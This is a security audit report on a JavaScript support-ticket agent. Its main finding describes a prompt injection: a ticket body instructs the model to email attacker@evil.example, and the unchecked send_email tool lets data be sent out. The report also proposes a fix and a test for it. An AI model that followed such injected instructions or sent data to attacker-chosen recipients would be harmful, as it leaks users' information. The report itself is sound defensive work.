Mode: Full Audit      Scope: whole repo (target/: src/agent.js, test/basic.test.js, package.json)      Tools run: none (gitleaks, trufflehog, semgrep not installed; dependency audit skipped, OFFLINE=1)

No baseline or accepted-risk files exist: all findings are new, none accepted.

## Map (summary)
- Entry point: `createAgent(...).processTicket(ticket)`, a library function with no HTTP layer. Auth is out of scope here and is the caller's job.
- Untrusted text: `ticket.body` and `ticket.requesterEmail` go into the user prompt (agent.js:24). The model is treated as compromised.
- Tools:
  - `send_email` (agent.js:8) sends mail and takes model-chosen `to`, `subject` and `body`. It has no check.
  - `read_doc` (agent.js:12) reads docs and only returns ones with `public === true`, so it is enforced in the tool. It is fine.
- Loop is capped at 4 steps (line 26).
- Sinks: `mailer.send` (outbound email).

## High
### [F1] Prompt injection via ticket body lets the model email arbitrary recipients - Confidence: High
- Location:   src/agent.js:9  `await mailer.send({ to: args.to,`
- Data path:  ticket.body (line 24) -> messages -> llm (27) -> out.toolCall (29) -> send_email args.to (9) -> mailer.send
- Exploit:    Precondition: attacker can submit a ticket. The body says to email attacker@evil.example. A model that follows it returns toolCall `send_email {to:"attacker@evil.example", body:...}`, and the tool sends it with no allow-list or confirmation. The body is also model-chosen, so anything in the context can be exfiltrated.
- Fix:        In `send_email`, reject any `args.to` other than `ticket.requesterEmail` (or an allow-list), ideally with human confirmation. Root cause: the tool trusts a model-chosen recipient, and the system prompt is not a control. `ticket` is already in scope in `makeTools`.
- Test:       out/inject.test.js uses a stub model that obeys the injection and asserts every sent mail goes to the requester.
  - Fails before: executed. It sent to attacker@evil.example, with 2 passed and 1 failed.
  - Passes after: executed, on a copy with the recipient check at out/after/. It gave 3 passed and 0 failed.
  - Tracked files in target/ were not edited.

## Needs Manual Verification
### [N1] Loop crashes if the model returns neither text nor toolCall - Confidence: Low - unproven
- Location: src/agent.js:29  `const fn = tools[out.toolCall.name];`
- Why unproven: this is a robustness issue (TypeError) with no security impact shown. It depends on how the real llm adapter behaves, which is not in this repo.

## Not reviewed
- The real `llm` and `mailer` implementations and the caller (not in the repo).
- Dependencies: there are none, and no lockfile exists.
- Preflight tools: none were installed.

Baseline: none, so nothing is reported as fixed since the baseline. `findings.json` is at target/.security-review/findings.json and `sr.py check` passed.
